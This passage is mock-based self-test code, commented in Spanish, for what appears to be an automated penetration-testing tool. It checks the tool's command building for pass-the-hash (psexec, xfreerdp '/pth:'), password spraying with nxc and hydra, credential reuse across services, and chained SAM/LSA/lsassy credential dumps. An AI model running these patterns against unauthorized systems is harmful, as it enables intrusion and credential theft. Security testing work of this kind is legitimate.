    # options.hashes.split(':') con ValueError → 0 hashes reportados en silencio. (#bug canon NTLM)
    assert _impacket_hashes("6c7a0cb1f77a26bb871c517dd43bfab1") == _LM_HASH_EMPTY + ":6c7a0cb1f77a26bb871c517dd43bfab1"
    assert _impacket_hashes(_LM_HASH_EMPTY + ":deadbeef") == _LM_HASH_EMPTY + ":deadbeef"   # ya trae ':' → intacto
    assert _impacket_hashes("aaaa:bbbb") == "aaaa:bbbb"

    # Scrub central de secretos en vuelo (commands.log + eco --verbose): con --hide-secrets
    # (SHOW_SECRETS=False) los secretos registrados se suman al mask; en claro NO. El mask explícito
    # de la llamada se respeta siempre. (#bug fuga de credencial a commands.log). Se usa
    # globals()[...] (como los monkeypatches del selftest) para no declarar SHOW_SECRETS local.
    _ss_save = SHOW_SECRETS
    _if_save = set(_INFLIGHT_SECRETS)
    try:
        _INFLIGHT_SECRETS.clear()
        _register_secret("Sup3rP@ss"); _register_secret(""); _register_secret("PASS"); _register_secret("***")
        assert _INFLIGHT_SECRETS == {"Sup3rP@ss"}, _INFLIGHT_SECRETS   # vacío/placeholders ignorados
        globals()["SHOW_SECRETS"] = False
        assert "Sup3rP@ss" in _effective_mask(())                      # --hide-secrets: se añade el registrado
        assert set(_effective_mask(("extra",))) >= {"extra", "Sup3rP@ss"}   # + el explícito
        globals()["SHOW_SECRETS"] = True
        assert _effective_mask(()) == ()                              # en claro: el registrado NO se añade
        assert _effective_mask(("extra",)) == ("extra",)             # el explícito sí (va siempre)
    finally:
        globals()["SHOW_SECRETS"] = _ss_save
        _INFLIGHT_SECRETS.clear(); _INFLIGHT_SECRETS.update(_if_save)
    assert _cred_use_cmd("ssh", "10.0.0.1", "bob", "x", port=2222).startswith("ssh bob@10.0.0.1 -p 2222")
    assert "xfreerdp" in _cred_use_cmd("rdp", "10.0.0.1", "bob", "x")
    assert _cred_use_cmd("smb", "10.0.0.1", "adm", "pw").startswith("impacket-psexec adm:pw@10.0.0.1")
    assert "-hashes :dead" in _cred_use_cmd("smb", "10.0.0.1", "adm", "dead", is_hash=True)
    assert _cred_use_cmd("mssql", "10.0.0.1", "sa", "pw").startswith("impacket-mssqlclient sa:pw@10.0.0.1")
    assert _cred_use_cmd("ftp", "10.0.0.1", "u", "p").startswith("ftp 10.0.0.1")
    # _cred_use_cmd: RDP con hash → '/pth:' (no '/p::hash'); MSSQL por Kerberos lleva dominio y FQDN del
    # DC (no la IP pelada); un protocolo genérico (wmi) con use_krb añade '-k'.
    _rdp_h = _cred_use_cmd("rdp", "10.0.0.1", "bob", "aabbcc", is_hash=True)
    assert "/pth:aabbcc" in _rdp_h and "/p:" not in _rdp_h.replace("/pth:", ""), _rdp_h
    _ms_k = _cred_use_cmd("mssql", "10.0.0.1", "bob", "pw", use_krb=True, domain="corp.local",
                          dc_host="dc01.corp.local")
    # -k necesita la credencial EN la línea para pedir el TGT (antes faltaba → no había ticket y abortaba):
    # password inline en el target; hash vía '-hashes :NT'.
    assert _ms_k.startswith("impacket-mssqlclient -k corp.local/bob:pw@dc01.corp.local -dc-ip 10.0.0.1"), _ms_k
    _ms_k_h = _cred_use_cmd("mssql", "10.0.0.1", "bob", "deadbeef", is_hash=True, use_krb=True,
                            domain="corp.local", dc_host="dc01.corp.local")
    assert "corp.local/bob@dc01.corp.local" in _ms_k_h and "-hashes :deadbeef" in _ms_k_h, _ms_k_h
    assert " -k " in _cred_use_cmd("wmi", "10.0.0.1", "bob", "pw", use_krb=True)
    assert " -k " not in _cred_use_cmd("wmi", "10.0.0.1", "bob", "pw")
    assert _cred_use_cmd("vnc", "10.0.0.1", "", "p", port=5900).startswith("vncviewer 10.0.0.1 5900")
    assert _cred_use_cmd("imap", "10.0.0.1", "u", "p").startswith("nxc imap 10.0.0.1 -u u -p p")  # genérico
    # P2 (operator-asked, visto en vivo HTB Sauna/EGOTISTICAL-BANK.LOCAL): sin --dns-server, nxc
    # falla con "Could not find a domain controller" — el Paso 0 de BloodHound vía _cred_use_cmd
    # (reuse-cred/spray/db-cred/provided-cred) debe llevarlo siempre, igual que el otro codepath
    # de recolección (_creds_enum) que ya lo tenía.
    assert "--dns-server 10.0.0.1" in _cred_use_cmd("ldap", "10.0.0.1", "u", "p")
    assert "--dns-server 10.0.0.1" in _cred_use_cmd("ldap", "10.0.0.1", "u", "aabbcc", is_hash=True)
    globals()["SHOW_SECRETS"] = False
    try:
        assert "-p '***'" in _cred_use_cmd("winrm", "10.0.0.1", "u", "s")          # máscara en -p
        assert "-H ***" in _cred_use_cmd("winrm", "10.0.0.1", "u", "s", is_hash=True)
    finally:
        globals()["SHOW_SECRETS"] = True

    # fp_mssql: los next-steps usan el placeholder USER:'PASS' (rellenable), NO 'sa:'/'Administrator'
    # fijos — así una credencial válida descubierta rellena el comando del quick-win (bug reportado
    # en vivo: el quick win de MSSQL enseñaba 'sa:'PASS'' aunque la válida era CT059:charlie1).
    _mssql_svc = [{"port": 1433, "proto": "tcp", "name": "ms-sql-s", "product": "Microsoft SQL Server 2019",
                   "version": "15.00.2000", "extrainfo": "", "tunnel": "", "banner": "", "scripts": {}}]
    _mssql_fp = fp_mssql("1.2.3.4", _mssql_svc, _mssql_svc, {}, False)
    assert any("USER:'PASS'" in n for n in _mssql_fp["next"]), _mssql_fp["next"]
    assert not any("sa:'PASS'" in n for n in _mssql_fp["next"]), _mssql_fp["next"]
    _mssql_fp["_valid_cred"], _mssql_fp["_valid_cred_admin"] = ("CT059", "charlie1"), False
    _fill_cred_placeholder([_mssql_fp])
    assert any("CT059:charlie1" in n for n in _mssql_fp["next"]), _mssql_fp["next"]   # rellenado con la cred real

    # _reuse_chain: una credencial hallada en un servicio se reprueba en los demás; si abre uno
    # nuevo (smb/ldap) se enumera con ella (la retroalimentación). robin (ya hallado por ssh) →
    # válido por smb → hallazgo de reutilización + _creds_enum por smb.
    _rz_cmds = []

    def _fake_rz(cmd, timeout=None, quiet=False, **kw):
        _rz_cmds.append(cmd)
        if "smb" in cmd and "robin" in cmd:
            return 0, "SMB 10.0.0.1 445 H [+] robin:*** "
        return 1, "x [-] STATUS_LOGON_FAILURE"

    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_rz
    try:
        _rz_smb, _rz_ssh = _fp("reuse-smb", "x", [445]), _fp("reuse-ssh", "x", [22])
        _rz_tried = {("robin", "pw", False, "ssh")}   # robin ya se encontró por ssh; falta probar smb
        _rz_enriched = set()
        _reuse_chain("10.0.0.1", {"smb": [{"port": 445}], "ssh": [{"port": 22}]},
                     {"smb": (445, None), "ssh": (22, 22)}, {"smb": _rz_smb, "ssh": _rz_ssh},
                     [{"user": "robin", "secret": "pw", "is_hash": False}], _rz_tried, _rz_enriched,
                     "FAKE_NXC", False, False, None, set(), None)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert ("robin", "pw", False, "smb") in _rz_tried              # se probó por smb (no estaba en tried)
    assert any(s == "alta" and "reutilizada" in t.lower() for s, t in _rz_smb["findings"])
    assert "smb" in _rz_enriched                                  # y se enumeró smb con la credencial reutilizada
    assert any("--shares" in " ".join(c) for c in _rz_cmds)       # _creds_enum corrió de verdad
    # _reuse_chain también deja la credencial confirmada en _valid_cred (para _fill_cred_placeholder,
    # más abajo) — "robin:pw" validó por SMB sin Pwn3d!, así que _valid_cred_admin debe ser False.
    assert _rz_smb.get("_valid_cred") == ("robin", "pw"), _rz_smb.get("_valid_cred")
    assert _rz_smb.get("_valid_cred_admin") is False

    # #2: _reuse_chain SALTA protocolos presentes en `buckets` pero ausentes de proto_meta
    # (mysql/postgres entran en la Fase 5d por cliente CLI, no por nxc, así que provided_creds_check
    # no los registra en proto_meta). Antes proto_meta[np] lanzaba KeyError y _phase_fail abortaba
    # TODA la retroalimentación (se perdían reutilizaciones cruzadas aún no corridas).
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), (lambda *a, **kw: (1, "x [-] STATUS_LOGON_FAILURE"))
    try:
        _k2_smb, _k2_tried = _fp("reuse-smb", "x", [445]), set()
        _reuse_chain("10.0.0.1", {"smb": [{"port": 445}], "mysql": [{"port": 3306}]},
                     {"smb": (445, 445)}, {"smb": _k2_smb},   # proto_meta/res_by_proto SIN mysql
                     [{"user": "admin", "secret": "pw", "is_hash": False}], _k2_tried, set(),
                     "FAKE_NXC", False, False, None, set(), None)   # NO debe lanzar KeyError('mysql')
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert ("admin", "pw", False, "smb") in _k2_tried                 # smb SÍ se probó
    assert not any(np == "mysql" for *_r, np in _k2_tried)            # mysql se saltó (sin KeyError)

    # provided_creds_check no debe perder lo que YA encontró (login válido, SAM/LSA…) si
    # _reuse_chain revienta a mitad (el bug real: un NUL en una credencial dumpeada abortaba toda
    # la fase y el host se quedaba sin NADA de "credenciales aportadas" en el informe, no solo sin
    # la retroalimentación). _reuse_chain real ya está cubierto arriba; aquí solo se comprueba que
    # una excepción DENTRO de ella no tira los footprint-dicts que provided_creds_check ya tenía.
    _real_reuse_chain = _reuse_chain

    def _boom_reuse_chain(ip, buckets, proto_meta, res_by_proto, cred_pool, tried, enriched,
                           nxc, local_auth, is_dc, base, ad_seen, domain, dc_host=None):
        next(iter(res_by_proto.values()))["findings"].append(("alta", "hallazgo justo antes de reventar"))
        raise ValueError("embedded null byte")

    import tempfile as _tempfile_pcc
    _pcc_base = Path(_tempfile_pcc.mkdtemp())
    globals()["_reuse_chain"] = _boom_reuse_chain
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), (lambda *a, **kw: (1, "STATUS_LOGON_FAILURE"))
    try:
        _pcc_results = provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}],
                                            [("svc_sql", "lucky7")], base=_pcc_base)
    finally:
        globals()["_reuse_chain"] = _real_reuse_chain
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert any("hallazgo justo antes de reventar" in t for r in _pcc_results for _, t in r["findings"])
    assert (_pcc_base / "error.log").exists()

    # #52: la ruta 1-a-1 respeta SHOW_SECRETS/--hide-secrets en el cmd/salida guardados, incluso en
    # un intento FALLIDO (que no genera hallazgo que la muestre). Antes el cmd SIEMPRE llevaba
    # '-p charlie1' y la salida cruda 'CT059:charlie1' en claro pase lo que pase, violando el
    # docstring de _sec_disp/_mask_out — confirmado en un findings.json real. Por defecto
    # (SHOW_SECRETS=True) sí sale en claro a propósito; con --hide-secrets debe desaparecer.
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (1, "SMB 1.2.3.4 445 WIN [-] WIN\\CT059:charlie1 STATUS_LOGON_FAILURE")
    try:
        _leak = provided_creds_check("1.2.3.4", [{"port": 445, "name": "microsoft-ds"}], [("CT059", "charlie1")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert "charlie1" in json.dumps(_leak, ensure_ascii=False)   # en claro por defecto (es tu propio input)
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (1, "SMB 1.2.3.4 445 WIN [-] WIN\\CT059:charlie1 STATUS_LOGON_FAILURE")
    globals()["SHOW_SECRETS"] = False
    try:
        _leak_hidden = provided_creds_check("1.2.3.4", [{"port": 445, "name": "microsoft-ds"}], [("CT059", "charlie1")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
        globals()["SHOW_SECRETS"] = True
    assert "charlie1" not in json.dumps(_leak_hidden, ensure_ascii=False), "contraseña en claro filtrada al footprint con --hide-secrets (#52)"

    # Regresión REAL (operador real: 'nxc smb IP -u charlie -p charlie --shares' A MANO confirmó
    # login y shares contra el 445, pero la Fase 5d la daba por inválida): con SMB en 139 Y 445
    # (el caso normal — nmap lista 139 antes que 445, orden ascendente), el código tomaba
    # 'ports[0]["port"]' SIN MIRAR cuál era el de nxc por defecto, y con 139 primero en la lista
    # forzaba '--port 139' — SMB sobre NetBIOS, un framing distinto al de 445 que aquí no daba NI
    # éxito NI STATUS_LOGON_FAILURE, salida vacía, credencial válida perdida en silencio. Ahora
    # debe preferir 445 (el default de nxc para smb) en cuanto esté entre los puertos detectados,
    # y NO añadir '--port' en absoluto (dp==port, ver 'if port and dp and port != dp').
    _p139_cmds = []

    def _fake_p139_rc(cmd, timeout=None, quiet=False, **kw):
        _p139_cmds.append(cmd)
        return 0, "SMB 10.0.0.1 445 DC01 [+] SOUPEDECODE.LOCAL\\charlie:charlie"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_p139_rc
    try:
        _p139_res = provided_creds_check("10.0.0.1",
                                         [{"port": 139, "name": "netbios-ssn"}, {"port": 445, "name": "microsoft-ds"}],
                                         [("charlie", "charlie")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert _p139_cmds and not any("--port" in c for c in _p139_cmds), _p139_cmds
    assert any(s == "alta" and "charlie:charlie" in t for r in _p139_res for s, t in r["findings"]), _p139_res

    # El mecanismo de '--port' SIGUE haciendo falta de verdad cuando el host es SOLO 139 (SIN
    # 445 en absoluto) — sin él, nxc probaría 445 por defecto contra un puerto que ni está
    # abierto. Mismo escenario que ya cubre _nxc_confirm_smb más abajo, pero aquí a través de
    # provided_creds_check() (Fase 5d) de verdad.
    _p139only_cmds = []

    def _fake_p139only_rc(cmd, timeout=None, quiet=False, **kw):
        _p139only_cmds.append(cmd)
        return 0, "SMB 10.0.0.1 139 DC01 [+] SOUPEDECODE.LOCAL\\charlie:charlie"
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_p139only_rc
    try:
        provided_creds_check("10.0.0.1", [{"port": 139, "name": "netbios-ssn"}], [("charlie", "charlie")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    assert _p139only_cmds and all("--port" in c and "139" in c for c in _p139only_cmds), _p139only_cmds

    # --local-auth en provided_creds_check: se añade en protocolos NTLM (smb, aquí) cuando
    # se pide, y se EXCLUYE a propósito en ssh (nxc no distingue dominio/local ahí — ver
    # _NXC_LOCAL_AUTH_PROTOS). Mock simple: ambos intentos fallan limpio, no hace falta
    # simular un Pwn3d! para esto, solo mirar qué argv construyó cada protocolo.
    _la_cmds = []

    def _fake_la_run_capture(cmd, timeout=None, quiet=False, **kw):
        _la_cmds.append(cmd)
        return 1, "SMB 10.0.0.1 445 DC01 [-] STATUS_LOGON_FAILURE"

    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_la_run_capture
    try:
        provided_creds_check("10.0.0.1",
                             [{"port": 445, "name": "microsoft-ds"}, {"port": 22, "name": "ssh"}],
                             [("eve", "Pass123")], local_auth=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin3, _real_run_capture3
    _la_smb = next(c for c in _la_cmds if "smb" in c)
    _la_ssh = next(c for c in _la_cmds if "ssh" in c)
    assert "--local-auth" in _la_smb
    assert "--local-auth" not in _la_ssh

    # provided_creds_check en modo bulk: nxc/run_capture mockeados (sin red) — comprueba
    # que escribe las DOS listas a fichero, pasa --continue-on-success (+--no-bruteforce
    # si se pide), pide quiet=True (no inunda la terminal), deja la contraseña en claro en el
    # output guardado por defecto (--hide-secrets la enmascara), y que los hallazgos (incluido
    # Pwn3d!) salen con la severidad
    # correcta — sin esto no hay forma de probar la rama bulk sin un nxc/objetivo real.
    # El propio Pwn3d! de "alice" encadena un volcado SAM/LSA automático (2 pasos más) Y la
    # nueva enumeración CON la credencial (_creds_enum: --shares/--users/--pass-pol/--rid-brute,
    # 4 pasos — ya NO se capan con is_dc: SAMR/LSA enumeran también cuentas LOCALES en un SMB
    # suelto, ver _creds_enum): el mock los responde vacíos/fallidos para no acoplar este test
    # al de _dump_sam_lsa/_creds_enum de arriba, que ya los cubren a fondo con datos reales.
    _real_nxc_bin2, _real_run_capture = nxc_bin, run_capture
    _real_hydra_bin_b = hydra_bin
    globals()["hydra_bin"] = lambda: None   # esta tanda cubre el camino nxc (fallback): hydra "ausente"

    def _fake_nxc_bin():
        return "FAKE_NXC"

    def _make_fake_run_capture(seen):
        def _fake_run_capture(cmd, timeout=None, quiet=False, **kw):
            seen.append((cmd, timeout, quiet))
            if "--sam" in cmd or "--lsa" in cmd or ("-M" in cmd and "lsassy" in cmd):
                return 1, "SMB 10.0.0.1 445 DC01 [-] STATUS_LOGON_FAILURE"
            # -u apunta a un fichero de verdad SOLO en la llamada bulk (userfile); en la
            # explícita (--creds-file, más abajo) o en _creds_enum, -u es el usuario literal
            # ("dave"/"alice") — así el mismo mock sirve para las tres sin asserts cruzados.
            uf_path = cmd[cmd.index("-u") + 1]
            if Path(uf_path).is_file():
                pf_path = cmd[cmd.index("-p") + 1]
                assert Path(uf_path).read_text().splitlines() == ["alice", "bob"]
                assert Path(pf_path).read_text().splitlines() == ["Summer2024", "Winter2024"]
                return 0, ("SMB 10.0.0.1 445 DC01 [+] CORP\\alice:Summer2024 (Pwn3d!)\n"
                           "SMB 10.0.0.1 445 DC01 [-] bob:Winter2024 STATUS_LOGON_FAILURE\n")
            return 1, "SMB 10.0.0.1 445 DC01 [-] STATUS_LOGON_FAILURE"
        return _fake_run_capture

    _seen_cmds = []
    _fake_rc_bulk = _make_fake_run_capture(_seen_cmds)
    globals()["nxc_bin"], globals()["run_capture"] = _fake_nxc_bin, _fake_rc_bulk
    _real_rcp_bulk = globals().get("_run_capture_progressive")
    globals()["_run_capture_progressive"] = lambda cmd, timeout=None, stall_timeout=None, quiet=False: _fake_rc_bulk(cmd, timeout=timeout, quiet=quiet)
    try:
        _bres = provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}], [],
                                     bulk=(["alice", "bob"], ["Summer2024", "Winter2024"], False))
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
        globals()["_run_capture_progressive"] = _real_rcp_bulk
    assert len(_seen_cmds) == 12   # 1 spray + 6 del volcado (SAM/LSA/-M lsassy/-M iis + batched loot + batched det) + 5 de _creds_enum (--shares/--users/--pass-pol/--rid-brute/--loggedon-users) — todo por el Pwn3d! de alice
    _cmd, _timeout, _quiet = _seen_cmds[0]
    assert _quiet is True and "--continue-on-success" in _cmd and "--no-bruteforce" not in _cmd
    assert _timeout and _timeout > 0
    _bstep = _bres[0]["steps"][0]
    assert "Summer2024" in _bstep["output"]   # contraseña en claro por defecto (--hide-secrets la enmascara)
    _bfindings = {(s, t) for s, t in _bres[0]["findings"]}
    assert any(s == "critica" and "alice:Summer2024" in t and "Pwn3d!" in t for s, t in _bfindings)   # ganadora en CLARO (botín)
    # el gap que motivó el fix: el spray (-U/-P) también dispara _creds_enum para la credencial
    # ganadora, no solo el bucle 1-a-1 — el fichero de contraseña de la llamada --shares es el
    # de ESA credencial (alice/Summer2024), no un -p vacío, y el secreto no va nunca en el argv
    _shares_cmd = next(c for c, _, _ in _seen_cmds if "--shares" in c)
    assert "alice" in _shares_cmd and "Summer2024" not in " ".join(_shares_cmd)
    assert _shares_cmd[_shares_cmd.index("-p") + 1].endswith(".pw")
    # con --no-bruteforce (palantir) debe pasarse --no-bruteforce a nxc también
    _seen_cmds2 = []
    globals()["nxc_bin"], globals()["run_capture"] = _fake_nxc_bin, _make_fake_run_capture(_seen_cmds2)
    try:
        provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}], [],
                             bulk=(["alice", "bob"], ["Summer2024", "Winter2024"], True))
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
    assert "--no-bruteforce" in _seen_cmds2[0][0]
    # creds explícitas (--creds-file) conviven con bulk SIN cruzarse: cada una es su propio
    # par; aquí basta con que no reviente y devuelva algo coherente (la cobertura del
    # bucle 1-a-1 ya existe más abajo con el footprint "reuse" de siempre).
    _seen_cmds3 = []
    globals()["nxc_bin"], globals()["run_capture"] = _fake_nxc_bin, _make_fake_run_capture(_seen_cmds3)
    try:
        _mix = provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}], [("dave", "ExplicitPass")],
                                    bulk=(["alice", "bob"], ["Summer2024", "Winter2024"], False))
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
    # 1 bulk + 6 del volcado encadenado (alice: --sam/--lsa/-M lsassy/-M iis/batched loot/batched det)
    # + 5 de _creds_enum (alice: --shares/--users/--pass-pol/--rid-brute/--loggedon-users) + 1
    # explícito de "dave" ("dave" no vuelve a disparar _creds_enum: "smb" ya está en 'enriched')
    assert len(_mix[0]["steps"]) == 13

    # Orden de protocolos (_CREDS_PROTO_PRIORITY): SMB y LDAP antes que WMI (más lento y con un
    # bug confirmado de nxc contra listas de usuarios) y que WinRM/RDP/MSSQL, sea el orden de
    # puertos que sea (aquí WMI/135 va ANTES que SMB/445 en 'services' — justo el caso real que
    # lo destapó: un DC con 135 abierto antes de 139/445 probaba 56 usuarios por WMI primero).
    # (LDAP va ANTES que SMB dentro de ese grupo — ver el test de más abajo para el motivo: por
    # LDAP la lista de usuarios del dominio sale en segundos; por SMB/SAMR puede tardar minutos
    # contra un AD grande, así que si LDAP ya la sacó, _creds_enum se salta --users/--rid-brute
    # por SMB.)
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), (
        lambda cmd, timeout=None, quiet=False, **kw: (1, "[-] STATUS_LOGON_FAILURE"))
    try:
        _ord_res = provided_creds_check("10.0.0.1",
            [{"port": 135, "name": "msrpc"}, {"port": 445, "name": "microsoft-ds"}, {"port": 389, "name": "ldap"}],
            [("eve", "Pass123")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
    _ord = [r["proto"] for r in _ord_res]
    assert _ord.index("reuse-smb") < _ord.index("reuse-wmi")
    assert _ord.index("reuse-ldap") < _ord.index("reuse-wmi")
    assert _ord.index("reuse-ldap") < _ord.index("reuse-smb")   # LDAP antes que SMB: --users es mucho más rápido ahí
    globals()["hydra_bin"] = _real_hydra_bin_b   # fin de la tanda que forzaba el fallback a nxc

    # known_ad_users=True (lo que pasa run_one cuando un --resume ANTERIOR ya dejó la lista
    # completa de usuarios del dominio con OTRA credencial/ejecución, ver prev_creds_provided):
    # ni LDAP ni SMB deberían relanzar --users/--rid-brute para la credencial NUEVA de este run.
    _known_cmds = {"ldap": [], "smb": []}

    def _fake_known_rc(cmd, timeout=None, stall_timeout=None, quiet=False, **kw):
        proto = cmd[1] if len(cmd) > 1 else ""
        if proto in _known_cmds:
            _known_cmds[proto].append(cmd)
        if len(cmd) == 7 and cmd[3:5] == ["-u", "frank"]:   # el login check 1-a-1, sin ningún flag de enum
            return 0, f"{proto.upper()} 10.0.0.1 445 DC01 [+] inlanefreight\\frank:Secret123"
        return 0, f"{proto.upper()} 10.0.0.1 445 DC01 [*] ok"
    _real_rcp_known, _real_certipy_known = globals().get("_run_capture_progressive"), globals().get("certipy_bin")
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_known_rc
    globals()["_run_capture_progressive"] = _fake_known_rc
    globals()["certipy_bin"] = lambda: None
    try:
        _kres = provided_creds_check("10.0.0.1",
            [{"port": 389, "name": "ldap"}, {"port": 445, "name": "microsoft-ds"}],
            [("frank", "Secret123")], known_ad_users=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
        globals()["_run_capture_progressive"], globals()["certipy_bin"] = _real_rcp_known, _real_certipy_known
    assert not any("--users" in c for c in _known_cmds["ldap"]), _known_cmds["ldap"]
    assert not any("--users" in c or "--rid-brute" in c for c in _known_cmds["smb"]), _known_cmds["smb"]
    assert any("--pass-pol" in c for c in _known_cmds["ldap"])
    assert any("--pass-pol" in c for c in _known_cmds["smb"])
    _kldap = next(r for r in _kres if r["proto"] == "reuse-ldap")
    _ksmb = next(r for r in _kres if r["proto"] == "reuse-smb")
    assert any(s == "info" and "me salto --users" in t for s, t in _kldap["findings"]), _kldap["findings"]
    assert any(s == "info" and "me salto --users/--rid-brute" in t for s, t in _ksmb["findings"]), _ksmb["findings"]

    # ── Fase 5d con HYDRA (nuevo): brute de listas ssh/ftp/smb por hydra ──
    # _parse_hydra_hits: formato real de hydra ('[PORT][service] host: IP login: U password: P')
    assert _parse_hydra_hits(
        "[DATA] attacking ftp://10.0.0.1:2121/\n"
        "[2121][ftp] host: 10.0.0.1   login: robin   password: s3cr3t\n"
        "1 of 1 target successfully completed, 1 valid password found\n"
    ) == [{"user": "robin", "password": "s3cr3t", "pwn3d": False}]
    # ssh/smb meten 'misc: (null)' entre host y login — el regex debe saltarlo (si no, 0 hits: el bug real)
    assert _parse_hydra_hits(
        "[22][ssh] host: 10.0.0.1   misc: (null)   login: robin   password: 7iz4rnckjsduza7\n"
    ) == [{"user": "robin", "password": "7iz4rnckjsduza7", "pwn3d": False}]
    # _hydra_bulk: FTP ok / SSH publickey sin hits / SSH hit pese a errores / SMB guest-map→omite / SMB normal→confirma.
    # nxc/hydra/run_capture mockeados (sin red); cmd[0] distingue hydra ("hydra") de nxc ("FAKE_NXC").
    _rhb, _rrc_h, _rnb_h = hydra_bin, run_capture, nxc_bin
    globals()["hydra_bin"] = lambda: "hydra"
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    try:
        # (a) FTP: hydra encuentra robin → hit directo, paso con la contraseña enmascarada
        globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (
            0, "[2121][ftp] host: 10.0.0.1   login: robin   password: s3cr3t\n")
        _rf = _fp("reuse-ftp", "x", [2121])
        assert _hydra_bulk(_rf, "ftp", "10.0.0.1", 2121, 21, ["robin"], ["s3cr3t"], False, "FAKE_NXC", False) == \
            [{"user": "robin", "password": "s3cr3t", "pwn3d": False}]
        assert _rf["steps"][0]["cmd"].startswith("hydra ")
        assert "s3cr3t" in _rf["steps"][0]["output"]   # en claro por defecto (--hide-secrets la enmascara)
        # (b) SSH solo-publickey y SIN hits: hydra 'method reply' → sin hits, hallazgo info
        globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (
            1, "[ERROR] target ssh://10.0.0.1:22/ does not support password authentication (method reply 4).\n")
        _rs = _fp("reuse-ssh", "x", [22])
        assert _hydra_bulk(_rs, "ssh", "10.0.0.1", 22, 22, ["jason"], ["aa", "bb"], False, "FAKE_NXC", False) == []
        assert any(s == "info" and "publickey" in t for s, t in _rs["findings"])
        # (b2) SSH con un hit PESE a errores 'does not support password auth' de cuentas publickey
        # mezcladas (el caso real: robin entra, jason es publickey) → el hit NO se descarta
        globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (
            0, "[22][ssh] host: 10.0.0.1   misc: (null)   login: robin   password: s3cr3t\n"
               "[ERROR] ssh target does not support password auth\n"
               "[ERROR] all children were disabled due too many connection errors\n")
        _rs2 = _fp("reuse-ssh", "x", [22])
        assert _hydra_bulk(_rs2, "ssh", "10.0.0.1", 22, 22, ["robin", "jason"], ["s3cr3t"], False, "FAKE_NXC", False) == \
            [{"user": "robin", "password": "s3cr3t", "pwn3d": False}]
        # (c) SMB guest-mapping: hydra avisa 'might accept any credential' → NO se omite; reintenta con
        # nxc --local-auth (auth local real, ignora el guest-trap) y saca el login verdadero (jason).
        _gm_cmds = []

        def _smb_gm(cmd, timeout=None, quiet=False, **kw):
            _gm_cmds.append(cmd)
            if cmd[0] == "hydra":
                return 0, ("[WARNING] 10.0.0.1 might accept any credential\n"
                           "[445][smb2] host: 10.0.0.1   misc: (null)   login: jason   password: Winter2024\n")
            return 0, "SMB 10.0.0.1 445 H [+] jason:Winter2024\n"   # nxc --local-auth = ground truth
        globals()["run_capture"] = _smb_gm
        _rsm = _fp("reuse-smb", "x", [445])
        _hgm = _hydra_bulk(_rsm, "smb", "10.0.0.1", 445, None, ["jason"], ["Winter2024"], False, "FAKE_NXC", False)
        assert any(h["user"] == "jason" for h in _hgm)                                # nxc --local-auth SÍ lo saca
        assert any("--local-auth" in c for c in _gm_cmds if c and c[0] != "hydra")    # y usó --local-auth (ignora guest-trap)
        assert any("might accept any credential" in st["note"] for st in _rsm["steps"])
        # (d) SMB normal (formato real con 'misc: (null)'): hydra encuentra alice → nxc la confirma admin (Pwn3d!)
        def _smb_ok(cmd, timeout=None, quiet=False, **kw):
            if cmd[0] == "hydra":
                return 0, "[445][smb2] host: 10.0.0.1   misc: (null)   login: alice   password: Pass123\n"
            return 0, "SMB 10.0.0.1 445 H [+] CORP\\alice:Pass123 (Pwn3d!)\n"
        globals()["run_capture"] = _smb_ok
        _rsm2 = _fp("reuse-smb", "x", [445])
        assert _hydra_bulk(_rsm2, "smb", "10.0.0.1", 445, None, ["alice"], ["Pass123"], False, "FAKE_NXC", False) == \
            [{"user": "alice", "password": "Pass123", "pwn3d": True}]
        # (e) hydra no pudo conectar y SIN hits → hallazgo 'media' (no un falso «sin credenciales»)
        globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (
            1, "[DATA] attacking ftp://10.0.0.1:2121/\n[ERROR] could not connect to ftp://10.0.0.1:2121 - No route to host\n")
        _rfe = _fp("reuse-ftp", "x", [2121])
        assert _hydra_bulk(_rfe, "ftp", "10.0.0.1", 2121, 21, ["robin"], ["x"], False, "FAKE_NXC", False) == []
        assert any(s == "media" and "NO significa" in t for s, t in _rfe["findings"])
        # (f) Regresión: SMB en puerto NO estándar (1445) debe llevar el puerto en el target de
